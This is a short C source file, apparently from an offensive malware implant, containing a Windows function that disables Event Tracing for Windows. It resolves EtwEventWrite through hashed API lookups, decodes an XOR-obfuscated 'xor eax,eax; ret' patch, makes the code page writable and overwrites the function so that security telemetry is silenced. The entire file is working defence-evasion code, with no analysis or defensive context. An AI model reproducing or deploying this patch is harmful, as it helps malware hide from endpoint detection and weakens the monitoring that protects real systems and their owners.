#include "zerin.h"

#ifdef _WIN32

#include <string.h>

typedef BOOL (WINAPI *PFN_VirtualProtect)(LPVOID, SIZE_T, DWORD, PDWORD);

int evasion_patch_etw(void) {
    void *pEtw = (void *)resolve_api(HASH_NTDLL, HASH_EtwEventWrite);
    if (!pEtw) return -1;

    // XOR-encoded: 0x33 0xC0 0xC3 = xor eax,eax; ret
    volatile BYTE key = 0xAA;
    BYTE enc[] = { 0x99, 0x6A, 0x69 };
    BYTE patch[3];
    for (int i = 0; i < 3; i++) patch[i] = enc[i] ^ key;

    PFN_VirtualProtect pVP = RESOLVE_API(HASH_KERNEL32, HASH_VirtualProtect, PFN_VirtualProtect);
    if (!pVP) return -1;

    DWORD oldProt;
    if (!pVP(pEtw, 8, PAGE_EXECUTE_READWRITE, &oldProt)) return -1;
    memcpy(pEtw, patch, 3);
    pVP(pEtw, 8, oldProt, &oldProt);
    SecureZeroMemory(patch, sizeof(patch));
    return 0;
}

#else

int evasion_patch_etw(void) { return 0; }

#endif
